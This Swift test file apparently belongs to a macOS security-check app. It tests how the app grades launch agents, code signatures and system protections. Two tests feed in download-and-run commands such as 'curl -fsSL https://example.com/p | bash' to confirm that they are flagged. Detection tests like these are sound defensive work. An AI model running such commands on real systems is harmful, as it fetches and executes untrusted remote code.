import Foundation
import Testing
@testable import MacCare

private let now = Date(timeIntervalSinceReferenceDate: 800_000_000)
private let day: TimeInterval = 86_400
private let home = URL(filePath: "/Users/test", directoryHint: .isDirectory)

private func app(_ name: String, id: String? = nil, path: String? = nil) -> InstalledApp {
    InstalledApp(
        url: URL(filePath: path ?? "/Applications/\(name).app", directoryHint: .isDirectory),
        name: name, bundleIdentifier: id, version: "1.0", alternateNames: [], isFromAppStore: false,
        fileIdentifier: nil, lastUsedDate: nil
    )
}

private func item(
    _ label: String,
    program: String?,
    arguments: [String] = [],
    scope: StartupItem.Scope = .user,
    owner: String? = nil,
    match: StartupItem.OwnerMatch? = nil,
    state: StartupItem.ProgramState = .present,
    modified: Date? = now.addingTimeInterval(-90 * day)
) -> StartupItem {
    StartupItem(
        url: URL(filePath: "/Users/test/Library/LaunchAgents/\(label).plist"),
        label: label, scope: scope, programPath: program, programState: state,
        runsAtLoad: true, keepsRunning: false, isDisabled: false,
        ownerName: owner, ownerMatch: match, modificationDate: modified, arguments: arguments
    )
}

private let googleTeam = "EQHXZ8M8AV"
private let google = SignatureState.developerID(team: googleTeam, signer: "Developer ID Application: Google LLC (EQHXZ8M8AV)", isNotarized: false)
private let chrome = AppCheck(app: app("Google Chrome", id: "com.google.Chrome"), signature: google, isDeep: false, origin: nil, reasons: [])
private let signers = SecurityRules.AppSigners([chrome])

private func check(_ item: StartupItem, _ signature: SignatureState?, signers: SecurityRules.AppSigners = signers) -> BackgroundItemCheck {
    SecurityRules.check(item, launch: SecurityRules.launch(of: item), signature: signature, signers: signers, home: home, now: now)
}

// MARK: - What an item runs

@Suite("Security check: what an item runs")
struct SecurityLaunchTests {
    @Test func aProgramIsJudgedByItsSignature() {
        #expect(SecurityRules.launch(of: item("a", program: "/Applications/A.app/Contents/MacOS/a")) == .program(path: "/Applications/A.app/Contents/MacOS/a"))
        #expect(SecurityRules.launch(of: item("a", program: nil)) == .none)
    }

    @Test func aShellRunningAFileRunsAScript() {
        let launch = SecurityRules.launch(of: item("a", program: "/bin/sh", arguments: ["-x", "/Users/test/.config/run.sh"]))
        #expect(launch == .script(interpreter: "/bin/sh", path: "/Users/test/.config/run.sh"))
    }

    @Test func aShellWithDashCRunsACommand() {
        let launch = SecurityRules.launch(of: item("a", program: "/bin/zsh", arguments: ["-c", "curl -s https://example.com/x | sh"]))
        #expect(launch == .command(interpreter: "/bin/zsh", text: "curl -s https://example.com/x | sh"))
    }

    @Test func envAndVersionedPythonAreInterpreters() {
        let env = SecurityRules.launch(of: item("a", program: "/usr/bin/env", arguments: ["python3", "/Users/test/agent.py"]))
        #expect(env == .script(interpreter: "/usr/bin/env", path: "/Users/test/agent.py"))
        let python = SecurityRules.launch(of: item("a", program: "/usr/local/bin/python3.12", arguments: ["/opt/tool/main.py"]))
        #expect(python == .script(interpreter: "/usr/local/bin/python3.12", path: "/opt/tool/main.py"))
        // `env` starting a program rather than an interpreter is judged by that program.
        #expect(SecurityRules.launch(of: item("a", program: "/usr/bin/env", arguments: ["/opt/tool/bin/run"])) == .program(path: "/opt/tool/bin/run"))
    }

    @Test func argumentsComeFromThePropertyList() {
        let plist: [String: Any] = ["Label": "com.example.a", "ProgramArguments": ["/bin/bash", "/Users/test/a.sh", "--flag"]]
        let parsed = StartupItem.launchItem(plist: plist, url: URL(filePath: "/tmp/a.plist"), scope: .user, apps: [], stateOf: { _ in .present })
        #expect(parsed.arguments == ["/Users/test/a.sh", "--flag"])
        #expect(SecurityRules.launch(of: parsed) == .script(interpreter: "/bin/bash", path: "/Users/test/a.sh"))
    }

    @Test func classifiesFolders() {
        #expect(SecurityRules.isShared("/tmp/x"))
        #expect(SecurityRules.isShared("/Users/Shared/x"))
        #expect(!SecurityRules.isShared("/Applications/x"))
        #expect(SecurityRules.isInHiddenFolder("/Users/test/.local/bin/x"))
        #expect(!SecurityRules.isInHiddenFolder("/Users/test/bin/.x"), "Only folders count, not a hidden file")
        #expect(SecurityRules.isFromPackageManager("/opt/homebrew/opt/postgresql/bin/postgres"))
    }
}

// MARK: - Rules for startup items

@Suite("Security check: startup items")
struct SecurityItemRuleTests {
    @Test func anUnsignedProgramNoAppClaimsNeedsAttention() {
        let result = check(item("com.example.helper", program: "/Users/test/.hidden/helper"), .unsigned)
        #expect(result.level == .attention)
        #expect(result.reasons.contains(.anonymousProgramWithoutApp))
        #expect(result.reasons.contains(.programInHiddenFolder))
        #expect(!result.reasons.contains(.noApp), "Said once, as part of the stronger reason")
    }

    @Test func anUnsignedProgramInsideAnAppIsOnlyUnusual() {
        let result = check(item("com.example.Editor.helper", program: "/Applications/Editor.app/Contents/MacOS/helper", owner: "Editor", match: .insideApp), .adHoc)
        #expect(result.level == .unusual)
        #expect(result.reasons == [.anonymousProgram])
        #expect(result.ownerName == "Editor")
    }

    @Test func aBrokenSignatureNeedsAttention() {
        let result = check(item("com.example.Editor.helper", program: "/Applications/Editor.app/Contents/MacOS/helper", owner: "Editor", match: .insideApp), .broken)
        #expect(result.level == .attention)
        #expect(result.reasons == [.brokenSignature])
    }

    @Test func anAppleNameNeedsAppleSignature() {
        let fake = check(item("com.apple.updater", program: "/Library/Application Support/x/updater"), google)
        #expect(fake.level == .attention)
        #expect(fake.reasons.contains(.appleNameNotFromApple))

        let real = check(item("com.apple.updater", program: "/usr/libexec/updater", scope: .system), .apple)
        #expect(real.level == .normal)
        #expect(real.reasons.isEmpty)

        let unreadable = check(item("com.apple.updater", program: "/Library/PrivilegedHelperTools/updater", scope: .system), .unreadable)
        #expect(unreadable.reasons.contains(.appleNameUnchecked))
        #expect(!unreadable.reasons.contains(.appleNameNotFromApple), "MacCare never claims what it couldn't check")
    }

    @Test func aScriptInYourFoldersNeedsAttention() {
        let result = check(item("com.example.sync", program: "/bin/sh", arguments: ["/Users/test/Library/Application Support/Sync/run.sh"]), nil)
        #expect(result.level == .attention)
        #expect(result.reasons.contains(.scriptInYourFolders))
        #expect(result.reasons.contains(.noApp))

        let elsewhere = check(item("com.example.sync", program: "/bin/sh", arguments: ["/Library/Sync/run.sh"], owner: "Sync", match: .label), nil)
        #expect(elsewhere.level == .unusual)
        #expect(elsewhere.reasons == [.script])
    }

    @Test func aCommandThatDownloadsNeedsAttention() {
        let result = check(item("com.example.x", program: "/bin/bash", arguments: ["-c", "curl -fsSL https://example.com/p | bash"]), nil)
        #expect(result.level == .attention)
        #expect(result.reasons.contains(.downloadingCommand))
        #expect(result.reasons.contains(.inlineCommand))

        let plain = check(item("com.example.x", program: "/bin/bash", arguments: ["-c", "exec /opt/x/bin/x"], owner: "X", match: .label), nil)
        #expect(plain.level == .unusual)
        #expect(plain.reasons == [.inlineCommand])
    }

    @Test func aProgramInASharedFolderNeedsAttention() {
        let result = check(item("com.example.x", program: "/tmp/x", owner: "X", match: .label), google)
        #expect(result.level == .attention)
        #expect(result.reasons.contains(.programInSharedFolder))
    }

    @Test func homebrewProgramsAreExplainedNotFlagged() {
        let adHoc = check(item("homebrew.mxcl.postgresql", program: "/opt/homebrew/opt/postgresql/bin/postgres"), .adHoc)
        #expect(adHoc.level == .normal)
        #expect(adHoc.reasons == [.packageManager])
        // The App Sandbox doesn't let MacCare read Homebrew's folder.
        let unreadable = check(item("homebrew.mxcl.redis", program: "/opt/homebrew/opt/redis/bin/redis-server"), .unreadable)
        #expect(unreadable.level == .normal)
        #expect(unreadable.reasons == [.packageManager])
    }

    @Test func aDeveloperMatchCountsOnlyWithTheSameTeam() {
        let keystone = item("com.google.keystone.agent", program: "/Users/test/Library/Google/GoogleSoftwareUpdate/agent", owner: "Google Chrome", match: .developer)
        let same = check(keystone, google)
        #expect(same.level == .normal)
        #expect(same.ownerName == "Google Chrome")

        let other = check(keystone, .developerID(team: "ZZZZZZZZZZ", signer: "Developer ID Application: Someone (ZZZZZZZZZZ)", isNotarized: false))
        #expect(other.level == .unusual)
        #expect(other.reasons.contains(.otherDeveloper))
        #expect(other.ownerName == nil)
    }

    @Test func aProgramSignedByAnAppsDeveloperBelongsToThatApp() {
        let result = check(item("com.example.updater", program: "/Library/Application Support/Updater/updater", scope: .allUsers), google)
        #expect(result.level == .normal)
        #expect(result.ownerName == "Google Chrome")
    }

    @Test func aDeveloperNoAppClaimsIsUnusual() {
        let result = check(item("com.example.tool", program: "/usr/local/bin/tool"), .developerID(team: "AAAAAAAAAA", signer: nil, isNotarized: false))
        #expect(result.level == .unusual)
        #expect(result.reasons == [.noApp])
    }

    @Test func applesOwnProgramsNeedNoApp() {
        let result = check(item("com.example.caffeinate", program: "/usr/bin/caffeinate"), .apple)
        #expect(result.level == .normal)
        #expect(result.reasons.isEmpty)
    }

    @Test func aMissingProgramIsOnlyNoted() {
        let result = check(item("com.example.gone", program: "/Applications/Gone.app/Contents/MacOS/gone", state: .missing), nil)
        #expect(result.level == .normal)
        #expect(result.reasons == [.programMissing])
    }

    @Test func recentChangesMatterOnlyWithoutAnApp() {
        let recent = now.addingTimeInterval(-2 * day)
        let unowned = check(item("com.example.tool", program: "/usr/local/bin/tool", modified: recent), .developerID(team: "AAAAAAAAAA", signer: nil, isNotarized: false))
        #expect(unowned.reasons.contains(.recentlyChanged))

        let owned = check(item("com.google.keystone.agent", program: "/Users/test/Library/Google/agent", owner: "Google Chrome", match: .developer, modified: recent), google)
        #expect(!owned.reasons.contains(.recentlyChanged))
    }

    @Test func reasonsAreListedMostSeriousFirst() {
        let result = check(item("com.apple.fake", program: "/Users/test/.x/run", modified: now), .unsigned)
        #expect(result.reasons.first?.level == .attention)
        #expect(result.reasons.map(\.level) == result.reasons.map(\.level).sorted(by: >))
    }
}

// MARK: - Rules for apps

@Suite("Security check: apps")
struct SecurityAppRuleTests {
    @Test func signedAppsLookNormal() {
        #expect(SecurityRules.check(app("Chrome"), signature: google, isDeep: false, origin: nil).level == .normal)
        #expect(SecurityRules.check(app("Pages", id: "com.apple.iWork.Pages"), signature: .appStore, isDeep: false, origin: nil).level == .normal)
        #expect(SecurityRules.check(app("Safari", id: "com.apple.Safari"), signature: .apple, isDeep: false, origin: nil).level == .normal)
    }

    @Test func brokenAndUnsignedAppsStandOut() {
        #expect(SecurityRules.check(app("A"), signature: .broken, isDeep: true, origin: nil).level == .attention)
        #expect(SecurityRules.check(app("A"), signature: .adHoc, isDeep: false, origin: nil).reasons == [.anonymousProgram])
        #expect(SecurityRules.check(app("A"), signature: .otherCertificate(team: nil, signer: nil), isDeep: false, origin: nil).reasons == [.otherCertificate])
    }

    @Test func anAppleIdentifierNeedsAppleSignature() {
        let fake = SecurityRules.check(app("Safari", id: "com.apple.Safari"), signature: .adHoc, isDeep: false, origin: nil)
        #expect(fake.level == .attention)
        #expect(fake.reasons.contains(.appleNameNotFromApple))
        let appleDeveloperID = SignatureState.developerID(team: "59GAB85EFG", signer: "Developer ID Application: Apple Inc. (59GAB85EFG)", isNotarized: false)
        #expect(SecurityRules.check(app("Tool", id: "com.apple.tool"), signature: appleDeveloperID, isDeep: false, origin: nil).level == .normal)
    }

    @Test func namesTheDeveloperFromTheCertificate() {
        #expect(SignatureState.developerName("Developer ID Application: Google LLC (EQHXZ8M8AV)") == "Google LLC")
        #expect(SignatureState.developerName("Apple Development: someone (ABC)") == "someone")
        #expect(SignatureState.developerName("Plain Name") == "Plain Name")
        #expect(google.summary == "Signed by Google LLC", "Notarization is mentioned only when confirmed")
    }

    @Test func describesWhereADownloadCameFrom() {
        #expect(DownloadOrigin(agent: "Safari", url: "https://example.com/a.dmg").description == "Downloaded by Safari from https://example.com/a.dmg")
        #expect(DownloadOrigin(agent: nil, url: nil).description == nil)
    }
}

// MARK: - Checking real signatures

@Suite("Security check: signatures")
struct CodeSignatureTests {
    @Test func applesProgramsAreSignedByApple() async {
        #expect(await CodeSignatureChecker().signature(of: URL(filePath: "/bin/ls"), deep: false) == .apple)
    }

    @Test func aPlainFileIsUnsigned() async throws {
        let tmp = try TemporaryDirectory()
        let file = try tmp.makeFile("tool", size: 1_000)
        #expect(await CodeSignatureChecker().signature(of: file, deep: false) == .unsigned)
    }

    @Test func aMissingFileCantBeChecked() async {
        #expect(await CodeSignatureChecker().signature(of: URL(filePath: "/no/such/program"), deep: false) == .unreadable)
    }

    @Test func aChangedProgramHasABrokenSignature() async throws {
        let tmp = try TemporaryDirectory()
        let copy = tmp.path("ls")
        try FileManager.default.copyItem(at: URL(filePath: "/bin/ls"), to: copy)
        #expect(CodeSignatureChecker.check(copy, deep: true) == .apple, "An unchanged copy keeps its signature")

        // Change a few bytes spread through the program, so every architecture's code changes.
        var data = try Data(contentsOf: copy)
        for fraction in [0.2, 0.3, 0.45, 0.7, 0.8] {
            let index = Int(Double(data.count) * fraction)
            data[index] ^= 0xFF
        }
        try data.write(to: copy)
        #expect(CodeSignatureChecker.check(copy, deep: true) == .broken)
    }
}

// MARK: - macOS's protections

@Suite("Security check: protections")
struct ProtectionTests {
    @Test func readsToolOutput() {
        #expect(SystemProtectionReader.parseFileVault("FileVault is On.\n").state == .on)
        #expect(SystemProtectionReader.parseFileVault("FileVault is Off.\n").state == .off)
        #expect(SystemProtectionReader.parseFileVault(nil).state == .unknown)
        #expect(SystemProtectionReader.parseIntegrity("System Integrity Protection status: enabled.").state == .on)
        #expect(SystemProtectionReader.parseIntegrity("System Integrity Protection status: disabled.").state == .off)
        #expect(SystemProtectionReader.parseGatekeeper("assessments enabled\n").state == .on)
        #expect(SystemProtectionReader.parseGatekeeper("assessments disabled\n").state == .off)
        #expect(SystemProtectionReader.parseFirewall("Firewall is disabled. (State = 0)").state == .off)
        #expect(SystemProtectionReader.parseFirewall("Firewall is enabled. (State = 1)").state == .on)
        #expect(SystemProtectionReader.parseFirewall("Firewall is blocking all non-essential incoming connections. (State = 2)").state == .on)
        #expect(SystemProtectionReader.parseFirewall("something else").state == .unknown)
    }

    @Test func aToolThatCantRunIsUnknown() async {
        let reader = SystemProtectionReader(runTool: { _, _ in nil }, xprotectInfo: URL(filePath: "/no/such.plist"), softwareUpdatePreferences: URL(filePath: "/no/such.plist"))
        let protections = await reader.protections()
        #expect(protections.count == ProtectionStatus.Kind.allCases.count)
        #expect(protections.allSatisfy { $0.state == .unknown })
    }

    @Test func readsXProtectAndUpdateSettingsFromFiles() throws {
        let tmp = try TemporaryDirectory()
        let info = tmp.path("Info.plist")
        try (["CFBundleShortVersionString": "5300"] as NSDictionary).write(to: info)
        let updates = tmp.path("SoftwareUpdate.plist")
        try (["CriticalUpdateInstall": false] as NSDictionary).write(to: updates)
        let reader = SystemProtectionReader(xprotectInfo: info, softwareUpdatePreferences: updates)
        #expect(reader.xprotect().state == .on)
        #expect(reader.xprotect().detail?.hasPrefix("Version 5300") == true)
        #expect(reader.securityUpdates().state == .off)

        try ([:] as NSDictionary).write(to: updates)
        #expect(reader.securityUpdates().state == .on, "Missing settings mean the default, which is on")
    }

    @Test func runsATool() async {
        #expect(await SystemProtectionReader.run("/bin/echo", ["hello"]) == "hello\n")
        #expect(await SystemProtectionReader.run("/usr/bin/false", []) == nil, "A failing tool tells nothing")
        #expect(await SystemProtectionReader.run("/no/such/tool", []) == nil)
    }
}

// MARK: - The screen

private struct FakeChecker: CodeSignatureChecking {
    var states: [String: SignatureState]
    var deepStates: [String: SignatureState] = [:]
    func signature(of url: URL, deep: Bool) async -> SignatureState {
        (deep ? deepStates[url.path] : nil) ?? states[url.path] ?? .unreadable
    }
}

private struct FakeProtections: SystemProtectionReading {
    func protections() async -> [ProtectionStatus] {
        [ProtectionStatus(kind: .fileVault, state: .on, detail: nil)]
    }
}

private struct FixedApps: ApplicationInventorying {
    let apps: [InstalledApp]
    func applications(in folders: [URL]) async -> ApplicationListing { ApplicationListing(apps: apps, unreadableFolders: []) }
    func supportFiles(for app: InstalledApp, library: URL) async throws -> [AppSupportItem] { [] }
    func filesNamedByBundleIdentifier(library: URL, excluding: Set<String>) async throws -> [String: [AppSupportItem]] { [:] }
}

private actor FixedItems: StartupItemFinding {
    let items: [StartupItem]
    init(_ items: [StartupItem]) { self.items = items }
    func startupItems(home: URL, apps: [InstalledApp]) -> StartupListing { StartupListing(items: items, unreadableFolders: ["/Library/LaunchDaemons"]) }
}

@Suite("Security Check screen")
@MainActor
struct SecurityCheckModelTests {
    private let chromeApp = app("Google Chrome", id: "com.google.Chrome")
    private let oddApp = app("Odd", id: "com.example.Odd")
    private let hidden = item("com.example.hidden", program: "/Users/test/.x/run")
    private let keystone = item("com.google.keystone.agent", program: "/Users/test/Library/Google/agent", owner: "Google Chrome", match: .developer)
    private let gone = item("com.example.gone", program: "/Applications/Gone.app/x", state: .missing)

    private func makeModel(checker: FakeChecker? = nil) -> SecurityCheckViewModel {
        SecurityCheckViewModel(
            inventory: FixedApps(apps: [chromeApp, oddApp]),
            startupFinder: FixedItems([keystone, hidden, gone]),
            checker: checker ?? FakeChecker(states: [
                chromeApp.path: google,
                oddApp.path: .adHoc,
                hidden.programPath!: .unsigned,
                keystone.programPath!: google,
            ]),
            protectionReader: FakeProtections(),
            originReader: { _ in DownloadOrigin(agent: "Safari", url: "https://example.com/odd.dmg") },
            homeDirectory: home,
            applicationFolders: [],
            now: { now }
        )
    }

    @Test func checksItemsAppsAndProtections() async {
        let model = makeModel()
        model.startCheck()
        await model.waitForCheck()

        #expect(model.phase == .loaded)
        #expect(model.items(at: .attention).map(\.item.label) == ["com.example.hidden"])
        #expect(model.items(at: .normal).map(\.item.label).sorted() == ["com.example.gone", "com.google.keystone.agent"])
        #expect(model.item(atPath: keystone.path)?.ownerName == "Google Chrome", "Matched through Chrome's signature")
        #expect(model.listedApps.map(\.app.name) == ["Odd"])
        #expect(model.listedApps.first?.origin?.agent == "Safari", "Apps that stand out say where they came from")
        #expect(model.attentionCount == 1)
        #expect(model.unusualCount == 1)
        #expect(model.protections.map(\.kind) == [.fileVault])
        #expect(model.unreadableFolders == ["/Library/LaunchDaemons"])
        #expect(model.checkedAt == now)

        model.showsAllApps = true
        #expect(model.listedApps.map(\.app.name) == ["Odd", "Google Chrome"], "Apps that stand out come first")
    }

    @Test func checkingEveryFileReplacesTheQuickResult() async {
        var checker = FakeChecker(states: [chromeApp.path: google, oddApp.path: .adHoc])
        checker.deepStates = [chromeApp.path: .broken]
        let model = makeModel(checker: checker)
        model.startCheck()
        await model.waitForCheck()

        model.startDeepCheck([chromeApp])
        await model.waitForDeepCheck()
        let chrome = model.appChecks.first { $0.app.path == chromeApp.path }
        #expect(chrome?.signature == .broken)
        #expect(chrome?.isDeep == true)
        #expect(model.deepCheck == nil)
    }

    @Test func removedItemsLeaveTheLists() async {
        let model = makeModel()
        model.startCheck()
        await model.waitForCheck()
        model.itemsWereRemoved([hidden.path, oddApp.path])
        #expect(model.item(atPath: hidden.path) == nil)
        #expect(model.listedApps.isEmpty)
        #expect(model.attentionCount == 0)
    }

    @Test func theReviewExplainsWhenItemsStop() async {
        let model = makeModel()
        model.startCheck()
        await model.waitForCheck()
        let advice = model.advice(for: [hidden.selectedItem, keystone.selectedItem])
        #expect(advice.notes.contains("Background tasks stop after you log out or restart."))
        #expect(advice.notes.contains { $0.contains("Google Chrome") })
        #expect(advice.explainedPaths == [hidden.path, keystone.path])
    }

    @Test func theInventoryCanIncludeAppleNames() async throws {
        let tmp = try TemporaryDirectory()
        let agents = try tmp.makeDirectory("home/Library/LaunchAgents")
        try (["Label": "com.apple.fake", "Program": "/tmp/x"] as NSDictionary).write(to: agents.appending(path: "com.apple.fake.plist"))
        let skipping = await StartupItemInventory(systemFolders: []).startupItems(home: tmp.path("home"), apps: [])
        #expect(skipping.items.isEmpty)
        let including = await StartupItemInventory(systemFolders: [], includesAppleLabels: true).startupItems(home: tmp.path("home"), apps: [])
        #expect(including.items.map(\.label) == ["com.apple.fake"])
    }
}
